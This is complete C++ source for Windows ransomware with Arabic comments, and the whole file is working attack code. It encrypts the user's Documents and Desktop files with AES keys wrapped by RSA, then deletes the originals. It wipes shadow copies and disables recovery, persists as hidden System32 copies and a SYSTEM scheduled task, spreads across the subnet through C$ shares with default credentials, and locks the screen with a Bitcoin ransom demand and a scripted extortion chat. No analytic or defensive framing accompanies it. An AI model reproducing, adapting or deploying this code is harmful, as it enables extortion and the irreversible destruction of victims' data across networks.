#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <winnetwk.h>
#include <lm.h>
#include <gdiplus.h>
#include <string>
#include <vector>
#include <thread>
#include <atomic>
#include <fstream>
#include <random>
#include <iostream>
#include <ctime>

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "mpr.lib")
#pragma comment(lib, "netapi32.lib")

using namespace Gdiplus;

// ================= CONFIG =================
const wchar_t* VALID_KEY = L"70077&7";
const wchar_t* BITCOIN_ADDR = L"bc1qvjwpceed2vrcu6spxndm6rkvs2l2ujul5tf0hp";
const wchar_t* AMOUNT_TEXT = L"$500 USD (~0.008 BTC)";

// ضع الـ Public Key هنا (من برنامج keygen)
const BYTE g_pubKey[] = { 0x06, 0x02, 0x00, 0x00, 0x00, 0xA4, 0x00, 0x00, 0x52, 0x53, 0x41, 0x31 };
const DWORD g_pubKeyLen = sizeof(g_pubKey);

// ================= GLOBALS =================
HWND g_hwnd = NULL, g_hEdit = NULL, g_hButton = NULL;
int g_timerSec = 100 * 3600;
bool g_blink = false, g_errorState = false, g_chatOpen = false;
std::atomic<bool> g_stop{false};
ULONG_PTR g_gdiplusToken;
HHOOK g_kbHook = NULL;
std::wstring g_chatLog = L"System: Hello. Your payment is being verified. How can I help you?\nالنظام: مرحباً. جاري التحقق من دفعك. كيف يمكنني مساعدتك؟\n\n";

// ================= FAULT TOLERANCE =================
#define SAFE(expr) do { try { expr; } catch(...) {} } while(0)
void SafeThread(void(*fn)()) {
    std::thread([fn]{
        try { fn(); } catch(...) {}
    }).detach();
}

// ================= HELPERS =================
std::wstring GetBotReply(const std::wstring& userMsg) {
    std::wstring lower = userMsg;
    for (auto& c : lower) c = towlower(c);
    if (lower.find(L"paid") != std::wstring::npos || lower.find(L"دفعت") != std::wstring::npos)
        return L"Hacker: Great. Please provide your Transaction ID (TXID).\nالهكر: رائع. يرجى تقديم رقم العملية (TXID).\n";
    if (lower.find(L"txid") != std::wstring::npos || lower.find(L"رقم") != std::wstring::npos)
        return L"Hacker: Received. Verifying on the blockchain. Please wait 15 minutes.\nالهكر: تم الاستلام. جاري التحقق. يرجى الانتظار 15 دقيقة.\n";
    if (lower.find(L"decrypt") != std::wstring::npos || lower.find(L"فك") != std::wstring::npos)
        return L"Hacker: After verification, the decryption tool will be sent to your email.\nالهكر: بعد التحقق، سيتم إرسال أداة فك التشفير.\n";
    return L"Hacker: Please be patient. Verification in progress.\nالهكر: يرجى التحلي بالصبر. جاري التحقق.\n";
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* p = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (p->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (p->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (p->vkCode == VK_F4 && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (p->vkCode == VK_LWIN || p->vkCode == VK_RWIN) return 1;
            if (p->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(g_kbHook, nCode, wParam, lParam);
}

void BlockTaskManager() {
    HKEY hKey;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, NULL, 0, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        DWORD v = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&v, sizeof(v));
        RegCloseKey(hKey);
    }
}

// ================= STEALTH =================
void DeployGhost(const std::wstring& src, const std::wstring& dst) {
    try {
        CreateDirectoryW(dst.substr(0, dst.find_last_of(L"\\")).c_str(), NULL);
        if (CopyFileW(src.c_str(), dst.c_str(), FALSE)) {
            SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_READONLY);
        }
    } catch(...) {}
}
void InstallGhosts() {
    try {
        wchar_t self[MAX_PATH]; GetModuleFileNameW(NULL, self, MAX_PATH);
        std::wstring s(self);
        DeployGhost(s, L"C:\\Windows\\System32\\svc_update.exe");
        DeployGhost(s, L"C:\\Windows\\System32\\win_health.exe");
        wchar_t appdata[MAX_PATH], progdata[MAX_PATH];
        SHGetFolderPathW(NULL, CSIDL_APPDATA, NULL, 0, appdata);
        SHGetFolderPathW(NULL, CSIDL_COMMON_APPDATA, NULL, 0, progdata);
        DeployGhost(s, std::wstring(appdata) + L"\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\win_update.exe");
        DeployGhost(s, std::wstring(progdata) + L"\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\win_update.exe");
        system("schtasks /create /tn \"WinHealth\" /tr \"C:\\Windows\\System32\\win_health.exe\" /sc onstart /ru SYSTEM /rl highest /f >nul 2>&1");
    } catch(...) {}
}
void GhostWatchdog() {
    while (true) {
        try {
            wchar_t self[MAX_PATH]; GetModuleFileNameW(NULL, self, MAX_PATH);
            if (GetFileAttributesW(L"C:\\Windows\\System32\\win_health.exe") == INVALID_FILE_ATTRIBUTES)
                DeployGhost(self, L"C:\\Windows\\System32\\win_health.exe");
        } catch(...) {}
        Sleep(2000);
    }
}

// ================= ENCRYPTION =================
bool IsExcluded(const std::wstring& path) {
    const wchar_t* excludes[] = { L"\\Windows\\", L"\\Program Files\\", L".locked", L".exe", L".dll" };
    std::wstring lower = path;
    for (auto& c : lower) c = towlower(c);
    for (auto ex : excludes) if (lower.find(ex) != std::wstring::npos) return true;
    return false;
}
void EncryptFile(const std::wstring& path) {
    try {
        std::ifstream in(path, std::ios::binary);
        if (!in) return;
        std::vector<BYTE> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
        in.close();
        if (data.size() < 100) return;

        HCRYPTPROV hProv; HCRYPTKEY hAes;
        CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT);
        CryptGenKey(hProv, CALG_AES_256, CRYPT_EXPORTABLE, &hAes);

        DWORD bufLen = (DWORD)data.size() + 4096;
        std::vector<BYTE> encBuf(bufLen);
        memcpy(encBuf.data(), data.data(), data.size());
        DWORD encLen = (DWORD)data.size();
        CryptEncrypt(hAes, 0, TRUE, 0, encBuf.data(), &encLen, bufLen);

        DWORD keyLen = 0;
        CryptExportKey(hAes, 0, PLAINTEXTKEYBLOB, 0, NULL, &keyLen);
        std::vector<BYTE> keyBlob(keyLen);
        CryptExportKey(hAes, 0, PLAINTEXTKEYBLOB, 0, keyBlob.data(), &keyLen);

        HCRYPTKEY hPub;
        if (!CryptImportKey(hProv, g_pubKey, g_pubKeyLen, 0, 0, &hPub)) { CryptDestroyKey(hAes); return; }

        DWORD rsaLen = 0;
        CryptEncrypt(hPub, 0, TRUE, 0, NULL, &rsaLen, 0);
        std::vector<BYTE> rsaEnc(rsaLen);
        memcpy(rsaEnc.data(), keyBlob.data(), keyBlob.size());
        DWORD rsaInLen = keyLen;
        CryptEncrypt(hPub, 0, TRUE, 0, rsaEnc.data(), &rsaInLen, rsaLen);

        std::ofstream out(path + L".locked", std::ios::binary);
        out.write((char*)rsaEnc.data(), 256);
        out.write((char*)encBuf.data(), encLen);
        out.close();
        DeleteFileW(path.c_str());
    } catch(...) {}
}
void EncryptAllFiles() {
    try {
        std::vector<std::wstring> dirs;
        wchar_t p[MAX_PATH];
        int cs[] = { CSIDL_PERSONAL, CSIDL_DESKTOPDIRECTORY };
        for (int c : cs) if (SUCCEEDED(SHGetFolderPathW(NULL, c, NULL, 0, p))) dirs.push_back(p);

        for (auto& dir : dirs) {
            WIN32_FIND_DATAW fd;
            HANDLE h = FindFirstFileW((dir + L"\\*").c_str(), &fd);
            if (h == INVALID_HANDLE_VALUE) continue;
            do {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                std::wstring full = dir + L"\\" + fd.cFileName;
                if (!IsExcluded(full)) EncryptFile(full);
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }
    } catch(...) {}
}

// ================= NETWORK SPREAD =================
void NetworkSpread() {
    try {
        system("ipconfig > %TEMP%\\ip.txt 2>&1");
        std::ifstream f(std::string(getenv("TEMP")) + "\\ip.txt");
        std::string line, subnet = "";
        while (std::getline(f, line)) {
            auto p = line.find("IPv4");
            if (p != std::string::npos) {
                auto c = line.find(':');
                std::string ip = line.substr(c + 1);
                size_t a = ip.find_first_not_of(" \t");
                ip = ip.substr(a, ip.find_last_not_of(" \t\r") - a + 1);
                subnet = ip.substr(0, ip.rfind('.'));
                break;
            }
        }
        if (subnet.empty()) return;

        for (int i = 1; i < 255; i++) {
            std::string ip = subnet + "." + std::to_string(i);
            if (system(("ping -n 1 -w 100 " + ip + " >nul 2>&1").c_str()) == 0) {
                std::wstring remote = L"\\\\" + std::wstring(ip.begin(), ip.end()) + L"\\C$";
                NETRESOURCEW nr = {}; nr.dwType = RESOURCETYPE_DISK; nr.lpRemoteName = (LPWSTR)remote.c_str();
                if (WNetAddConnection2W(&nr, L"admin", L"admin", 0) == NO_ERROR) {
                    wchar_t self[MAX_PATH]; GetModuleFileNameW(NULL, self, MAX_PATH);
                    std::wstring dst = remote + L"\\Users\\Public\\win_update.exe";
                    CopyFileW(self, dst.c_str(), FALSE);
                    WNetCancelConnection2W(remote.c_str(), 0, TRUE);
                }
            }
        }
    } catch(...) {}
}

// ================= RECOVERY KILLER =================
void KillRecovery() {
    try {
        system("vssadmin delete shadows /all /quiet >nul 2>&1");
        system("bcdedit /set {default} recoveryenabled No >nul 2>&1");
    } catch(...) {}
}

// ================= SELF DESTRUCT =================
void SelfDestruct() {
    try {
        system("taskkill /f /im win_health.exe >nul 2>&1");
        system("taskkill /f /im svc_update.exe >nul 2>&1");
        system("schtasks /delete /tn \"WinHealth\" /f >nul 2>&1");
        DeleteFileW(L"C:\\Windows\\System32\\win_health.exe");
        DeleteFileW(L"C:\\Windows\\System32\\svc_update.exe");
        
        wchar_t self[MAX_PATH]; GetModuleFileNameW(NULL, self, MAX_PATH);
        std::ofstream bat("C:\\Windows\\Temp\\clean.bat");
        bat << "@echo off\ntimeout /t 2 /nobreak >nul\ndel /f /q \"" << self << "\"\ndel /f /q \"%~f0\"\n";
        bat.close();
        STARTUPINFOW si = { sizeof(si) }; si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi;
        CreateProcessW(NULL, L"C:\\Windows\\Temp\\clean.bat", NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    } catch(...) {}
    ExitProcess(0);
}

// ================= BLOOD GUI =================
void DrawBlood(Graphics& g, int W, int H) {
    try {
        SolidBrush blood(Color(200, 120, 0, 0)), dark(Color(255, 50, 0, 0));
        srand((unsigned)time(NULL));
        for (int i = 0; i < 40; i++) {
            int x = rand() % W, y = rand() % H, r = rand() % 80 + 20;
            g.FillEllipse(&blood, x, y, r, r);
            for (int j = 0; j < 5; j++) g.FillEllipse(&dark, x + rand() % 150 - 75, y + rand() % 150 - 75, rand() % 15 + 5, rand() % 15 + 5);
        }
    } catch(...) {}
}

void OnPaint(HWND hwnd) {
    try {
        PAINTSTRUCT ps; HDC hdc = BeginPaint(hwnd, &ps);
        int W = GetSystemMetrics(SM_CXSCREEN), H = GetSystemMetrics(SM_CYSCREEN);
        HDC mem = CreateCompatibleDC(hdc); HBITMAP bm = CreateCompatibleBitmap(hdc, W, H);
        SelectObject(mem, bm); Graphics g(mem);

        g.FillRectangle(&SolidBrush(Color(255, 0, 0, 0)), 0, 0, W, H);
        DrawBlood(g, W, H);
        
        FontFamily ff(L"Impact"); Font fontTitle(&ff, 80, FontStyleBold, UnitPixel);
        Font fontMono(L"Consolas", 24, FontStyleBold, UnitPixel);
        
        SolidBrush red(Color(255, 255, 0, 0)), white(Color(255, 255, 255, 255)), green(Color(255, 0, 255, 0));
        StringFormat center; center.SetAlignment(StringAlignmentCenter);

        g.DrawString(L"☠ SYSTEM DESTROYED ☠", -1, &fontTitle, RectF(0, 20, (REAL)W, 100), &center, &red);
        g.DrawString(L"تم تدمير النظام وقفل الملفات", -1, &fontMono, RectF(0, 100, (REAL)W, 50), &center, &white);
        g.DrawString(AMOUNT_TEXT, -1, &fontTitle, RectF(0, 200, (REAL)W, 100), &center, &white);
        g.DrawString(BITCOIN_ADDR, -1, &fontMono, RectF(0, 300, (REAL)W, 50), &center, &green);

        wchar_t timer[64]; swprintf(timer, 64, L"%02d:%02d:%02d", g_timerSec/3600, (g_timerSec%3600)/60, g_timerSec%60);
        g.DrawString(timer, -1, &fontTitle, RectF(0, 450, (REAL)W, 100), &center, g_blink ? &red : &white);

        if (g_chatOpen) {
            g.DrawString(g_chatLog.c_str(), -1, &fontMono, RectF(200, 600, (REAL)W-400, 300), &center, &white);
        }

        BitBlt(hdc, 0, 0, W, H, mem, 0, 0, SRCCOPY);
        DeleteObject(bm); DeleteDC(mem); EndPaint(hwnd, &ps);
    } catch(...) { EndPaint(hwnd, &ps); }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    try {
        switch (msg) {
        case WM_CREATE:
            SetTimer(hwnd, 1, 1000, NULL); SetTimer(hwnd, 2, 500, NULL);
            g_hEdit = CreateWindowExW(0, L"EDIT", L"", WS_CHILD | WS_VISIBLE | ES_CENTER | ES_PASSWORD | WS_BORDER, 0, 0, 400, 45, hwnd, (HMENU)101, NULL, NULL);
            g_hButton = CreateWindowExW(0, L"BUTTON", L"UNLOCK", WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON | BS_FLAT, 0, 0, 400, 45, hwnd, (HMENU)102, NULL, NULL);
            CreateWindowExW(0, L"BUTTON", L"I Have Paid", WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON, 0, 0, 400, 40, hwnd, (HMENU)104, NULL, NULL);
            return 0;
        case WM_SIZE:
            SetWindowPos(g_hEdit, NULL, LOWORD(lParam)/2 - 200, HIWORD(lParam) - 280, 400, 45, SWP_NOZORDER);
            SetWindowPos(g_hButton, NULL, LOWORD(lParam)/2 - 200, HIWORD(lParam) - 220, 400, 45, SWP_NOZORDER);
            SetWindowPos(GetDlgItem(hwnd, 104), NULL, LOWORD(lParam)/2 - 200, HIWORD(lParam) - 160, 400, 40, SWP_NOZORDER);
            return 0;
        case WM_COMMAND:
            if (LOWORD(wParam) == 102) {
                wchar_t buf[256]; GetWindowTextW(g_hEdit, buf, 256);
                if (wcscmp(buf, VALID_KEY) == 0) { ShowWindow(hwnd, SW_HIDE); SelfDestruct(); }
                else { g_errorState = true; InvalidateRect(hwnd, NULL, FALSE); MessageBeep(MB_ICONERROR); }
            } else if (LOWORD(wParam) == 104) {
                g_chatOpen = true;
                g_chatLog += L"Hacker: Awaiting your Transaction ID.\nالهكر: في انتظار رقم العملية.\n";
                InvalidateRect(hwnd, NULL, FALSE);
            }
            return 0;
        case WM_TIMER:
            if (wParam == 1) { if (g_timerSec > 0) g_timerSec--; InvalidateRect(hwnd, NULL, FALSE); }
            else if (wParam == 2) { g_blink = !g_blink; InvalidateRect(hwnd, NULL, FALSE); }
            return 0;
        case WM_PAINT: OnPaint(hwnd); return 0;
        case WM_CLOSE: case WM_DESTROY: return 0;
        case WM_SYSCOMMAND:
            if ((wParam & 0xFFF0) == SC_CLOSE || (wParam & 0xFFF0) == SC_MINIMIZE || (wParam & 0xFFF0) == SC_MAXIMIZE) return 0;
            break;
        }
    } catch(...) {}
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, PWSTR, int) {
    GdiplusStartupInput gdiplusStartupInput; GdiplusStartup(&g_gdiplusToken, &gdiplusStartupInput, NULL);
    
    // تشغيل الأنظمة في الخلفية بحماية من الأخطاء
    SafeThread(InstallGhosts);
    SafeThread(GhostWatchdog);
    SafeThread(BlockTaskManager);
    SafeThread(KillRecovery);
    SafeThread(EncryptAllFiles);
    SafeThread(NetworkSpread);

    try {
        g_kbHook = SetWindowsHookEx(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);
    } catch(...) {}

    WNDCLASSW wc = {}; wc.lpfnWndProc = WndProc; wc.hInstance = hInst; wc.lpszClassName = L"BloodGUI";
    RegisterClassW(&wc);
    int W = GetSystemMetrics(SM_CXSCREEN), H = GetSystemMetrics(SM_CYSCREEN);
    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"BloodGUI", L"SYSTEM DESTROYED", WS_POPUP | WS_VISIBLE, 0, 0, W, H, NULL, NULL, hInst, NULL);
    
    std::thread([]{ while (true) { try { HWND tb = FindWindowW(L"Shell_TrayWnd", NULL); if (tb) { ShowWindow(tb, SW_HIDE); EnableWindow(tb, FALSE); } } catch(...) {} Sleep(1000); } }).detach();
    std::thread([]{ while (true) { try { SetWindowPos(g_hwnd, HWND_TOPMOST, 0,0,0,0, SWP_NOMOVE|SWP_NOSIZE); SetForegroundWindow(g_hwnd); } catch(...) {} Sleep(500); } }).detach();
    
    MSG msg; while (GetMessageW(&msg, NULL, 0, 0)) { TranslateMessage(&msg); DispatchMessageW(&msg); }
    if (g_kbHook) UnhookWindowsHookEx(g_kbHook);
    GdiplusShutdown(g_gdiplusToken);
    return 0;
}